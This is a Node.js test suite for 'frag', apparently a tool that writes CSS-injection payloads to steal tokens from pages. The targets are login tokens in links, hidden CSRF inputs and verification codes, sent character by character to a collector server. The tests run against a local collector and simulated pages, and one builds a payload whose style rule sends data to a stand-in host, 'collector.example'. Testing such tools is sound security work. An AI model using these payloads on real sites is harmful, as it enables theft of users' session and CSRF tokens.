'use strict';

// Runs bin/frag.js as an agent would: a collector process plus one short
// process per step, replaying the requests each written payload would trigger.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawn } = require('node:child_process');
const { once } = require('node:events');

const B = require('../public/blind');
const { SEED, rng, leak, parsePayload } = require('./helpers');
const { el, page, requests } = require('./blind-helpers');

const CLI = path.join(__dirname, '..', 'bin', 'frag.js');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'frag-cli-'));
const out = path.join(dir, 'payload.html');
const env = { ...process.env, FRAG_SETTLE_MS: '200' };

let collector;
let base;

async function run(...args) {
  const child = spawn(process.execPath, [CLI, ...args], { env: { ...env, FRAG_SERVER: base } });
  let stdout = '';
  let stderr = '';
  child.stdout.on('data', d => { stdout += d; });
  child.stderr.on('data', d => { stderr += d; });
  const [code] = await once(child, 'close');
  const json = s => { try { return JSON.parse(s); } catch { return null; } };
  return { code, stdout, stderr, data: json(stdout), error: json(stderr)?.error };
}

const get = route => fetch(`${base}/${route}`).then(r => r.arrayBuffer());
const inject = value => Promise.all(leak(parsePayload(fs.readFileSync(out, 'utf8')), value).requests
  .map(({ path }) => get(path)));
const injectBlind = (doc, payload) => Promise.all([...requests(doc, payload)].map(get));

test.before(async () => {
  collector = spawn(process.execPath, [CLI, 'serve', '--port', '0', '--bind', '127.0.0.1'], { env });
  const [ready] = await once(collector.stdout, 'data');
  base = JSON.parse(ready).url;
});

test.after(async () => {
  const exited = once(collector, 'exit');
  collector.kill();
  await exited;
  fs.rmSync(dir, { recursive: true, force: true });
});

test('cli: targeted anchor and hidden input', async () => {
  const r = rng(SEED + 40);
  const secret = r.hex(40);
  const anchor = await run('payload', '--selector', 'a[href*="token="]', '--length', '40',
    '--start', 'token=', '--end', '&op=login', '--out', out);
  assert.equal(anchor.code, 0, anchor.stderr);
  assert.equal(anchor.data.attribute, 'href');
  assert.equal(anchor.data.bytes, fs.statSync(out).size);
  assert.ok(!anchor.stdout.includes('sample'), 'the sample token could pass for a real one');

  assert.equal((await run('token')).code, 3, 'nothing has arrived yet');
  const waiting = run('token', '--wait', '20');
  await inject(`https://example.com/?token=${secret}&op=login`);
  const result = await waiting;
  assert.equal(result.code, 0, result.stdout);
  assert.equal(result.data.token, secret);
  assert.equal(result.data.ambiguous, false);

  const mixed = 'Ab3d+fG/9JkL=N0pQrSt+vWx/z1234567=';
  const hidden = await run('payload', '--selector', 'input[name="csrf"]', '--length', String(mixed.length),
    '--charset', 'base64', '--out', out);
  assert.deepEqual([hidden.data.attribute, hidden.data.host, hidden.data.window, hidden.data.exact], ['value', 'has', 3, false]);
  await inject(mixed);
  assert.equal((await run('token', '--wait', '20')).data.token, mixed);

  const exact = await run('payload', '--selector', 'input[name="csrf"]', '--length', String(mixed.length),
    '--charset', 'base64', '--exact', '--out', out);
  assert.equal(exact.data.exact, true);
  assert.ok(exact.data.bytes > 2 * hidden.data.bytes);
  await inject(mixed);
  assert.equal((await run('token', '--wait', '20')).data.token, mixed);
});

test('cli: ambiguous results are flagged', async () => {
  // Its repeated windows can be put together in more than one order.
  await run('payload', '--selector', 'input', '--length', '24', '--window', '3', '--out', out);
  const secret = 'aabcaabdaabcaabeaabcaabd';
  await inject(secret);
  const { code, data } = await run('token', '--wait', '20');
  assert.equal(code, 0);
  assert.equal(data.ambiguous, true, JSON.stringify(data));
  assert.ok(data.candidates.includes(secret), JSON.stringify(data));
});

test('cli: a burst that cannot give a token fails without using up --wait', async () => {
  for (const [start, length, expected] of [['nope=', '40', null], ['token=', '39', 'ab']]) {
    await run('payload', '--selector', 'a', '--length', length, '--start', start, '--out', out);
    await inject('/?token=ab0123456789cdef0fedcba98765432100112233');
    const began = Date.now();
    const { code, data } = await run('token', '--wait', '60');
    assert.equal(code, 4, JSON.stringify(data));
    assert.equal(data.status, 'failed');
    assert.equal(data.start, expected);
    assert.ok(data.chunks > 0);
    assert.ok(Date.now() - began < 30000);
  }
});

test('cli: blind recon, fields, extract, tokens', async () => {
  const r = rng(SEED + 41);
  const csrf = r.hex(40);
  const code = r.hex(24);
  const form = el('form', {});
  const doc = page([form,
    el('input', { type: 'hidden', name: 'csrf', value: csrf }, { form }),
    el('meta', { name: 'csrf-param', content: 'not, a token' }),
    el('a', { href: `/verify?code=${code}` })]);

  const targets = ['input', 'meta', 'url'];
  assert.equal((await run('blind', 'recon', '--targets', targets.join(), '--out', out)).code, 0);
  assert.equal(fs.readFileSync(out, 'utf8'), B.generateReconCSS({ targets }, base));
  assert.equal((await run('blind', 'extract', '--all', '--out', out)).code, 3, 'recon has not run');
  await injectBlind(doc, B.reconPayload({ targets }));
  const found = await run('blind', 'fields', '--wait', '20');
  assert.equal(found.code, 0);
  assert.deepEqual(found.data.fields.map(f => [f.kind, f.name, f.charset]),
    [['input', 'csrf', 'hex'], ['meta', 'csrf-param', false], ['a', 'code', null]]);

  for (const [field, message] of [['input:nonce', /did not find/], ['meta:csrf-param', /no supported charset/],
    ['a:code:ebcdic', /charset must be/], ['csrf', /KIND:NAME/]]) {
    const bad = await run('blind', 'extract', '--field', field, '--out', out);
    assert.equal(bad.code, 2, field);
    assert.match(bad.error, message);
  }
  for (const exact of [false, true]) {
    const one = await run('blind', 'extract', '--field', 'a:code:alnum', ...(exact ? ['--exact'] : []), '--out', out);
    assert.deepEqual(one.data.fields.map(f => [f.name, f.charset, f.window, f.exact]), [['code', 'alnum', 3, exact]]);
  }

  const all = await run('blind', 'extract', '--all', '--out', out);
  assert.deepEqual(all.data.fields.map(f => [f.name, f.charset, f.window]), [['csrf', 'hex', 4], ['code', 'hex', 4]]);
  const fields = all.data.fields.map(f => ({ ...f, windowSize: f.window }));
  assert.equal(fs.readFileSync(out, 'utf8'), B.generateBlindCSS(fields, base));
  await injectBlind(doc, B.extractPayload(fields));
  const { code: exit, data } = await run('blind', 'tokens', '--wait', '20');
  assert.equal(exit, 0);
  for (const [i, secret] of [csrf, code].entries()) {
    assert.ok((data.results[i].candidates || [data.results[i].token]).includes(secret), JSON.stringify(data));
  }

  assert.equal((await run('reset')).code, 0);
  assert.equal((await run('blind', 'tokens')).code, 3);
});

test('cli: blind one-shot', async () => {
  const secret = 'Ab3dEfGh9JkLmN0pQrStUvWxYz12345678';
  const { code, data } = await run('blind', 'one-shot', '--input-names', 'nonce,sid', '--out', out);
  assert.equal(code, 0);
  assert.deepEqual(data.fields.map(f => [f.kind, f.names]), [['input', ['nonce', 'sid']]]);
  const cfg = { targets: ['input'], inputNames: ['nonce', 'sid'] };
  const fields = B.oneShotFields(cfg, data.fields[0].id);
  assert.equal(fs.readFileSync(out, 'utf8'), B.generateOneShotCSS(fields, cfg, base));

  const paths = [...requests(page([el('input', { type: 'hidden', name: 'sid', value: secret })]), B.oneShotPayload(fields, cfg))];
  await Promise.all(paths.map(get));
  const result = await run('blind', 'tokens', '--wait', '20');
  assert.equal(result.code, 0);
  assert.equal(result.data.results[0].name, 'sid');
  assert.ok((result.data.results[0].candidates || [result.data.results[0].token]).includes(secret));

  // A page with nothing to extract is a finished extraction, not a pending one.
  await run('blind', 'one-shot', '--input-names', 'nonce', '--out', out);
  await get('r/iu/x');
  const none = await run('blind', 'tokens', '--wait', '20');
  assert.deepEqual([none.code, none.data.status, none.data.results[0].status], [4, 'failed', 'none']);
});

test('cli: --collector and --out -', async () => {
  const { code, stdout, stderr } = await run('payload', '--selector', 'a', '--length', '8', '--window', '3',
    '--collector', 'https://collector.example/x/', '--out', '-');
  assert.equal(code, 0);
  assert.match(stdout, /^<style>.*url\(https:\/\/collector\.example\/x\/abc\).*<\/style>$/s);
  assert.equal(JSON.parse(stderr).bytes, Buffer.byteLength(stdout));

  for (const args of [['payload', '--selector', 'a', '--length', '8', '--window', '3'], ['blind', 'recon'], ['blind', 'one-shot']]) {
    const { code: ok, data } = await run(...args, '--drop-scheme', '--out', out);
    assert.equal(ok, 0);
    assert.equal(data.collector, base.replace('http://127.0.0.1', '//127.1'));
    const css = fs.readFileSync(out, 'utf8');
    assert.ok(css.includes(`url(${data.collector}/`) && !css.includes('http:'));
  }
});

test('cli: bad usage exits 2 and leaves the collector alone', async () => {
  await run('payload', '--selector', 'b', '--length', '9', '--out', out);
  const good = ['payload', '--selector', 'a', '--length', '8', '--out', out];
  for (const [args, message] of [
    [['nonsense'], /unknown command/],
    [['blind'], /unknown command/],
    [['token', '--wait', 'soon'], /--wait/],
    [['payload', '--length', '8', '--out', out], /--selector is required/],
    [['payload', '--selector', 'a', '--out', out], /--length is required/],
    [['payload', '--selector', 'a', '--length', '8'], /--out is required/],
    [[...good, '--charset', 'octal'], /--charset must be one of/],
    [[...good, '--charset', 'alnum', '--window', '4'], /--window must be 3 for alnum/],
    [[...good, '--exact'], /--exact is for charsets other than hex/],
    [['blind', 'one-shot', '--url-exact', '--out', out], /--url-exact is for/],
    [[...good, '--collector', 'http://x/)'], /--collector must be/],
    [[...good, '--lenght', '8'], /lenght/],
    [['blind', 'one-shot', '--input-names', 'bogus', '--out', out], /unknown bogus/],
    [['blind', 'one-shot', '--meta-names', 'csrf', '--out', out], /needs "meta"/],
    [['blind', 'extract', '--out', out], /--all or one or more --field/],
  ]) {
    const { code, stdout, error } = await run(...args);
    assert.equal(code, 2, args.join(' '));
    assert.equal(stdout, '');
    assert.match(error, message);
  }
  assert.equal((await run('status')).data.targeted.selector, 'b');
});

test('cli: an unreachable collector is an error', async () => {
  const { code, error } = await run('status', '--server', 'http://127.0.0.1:1');
  assert.equal(code, 1);
  assert.match(error, /frag serve/);
});

test('cli: help and names need no collector', async () => {
  const help = await run('--help');
  assert.equal(help.code, 0);
  assert.match(help.stdout, /Usage: frag/);
  assert.deepEqual((await run('blind', 'names')).data.input, B.INPUT_NAMES);
});
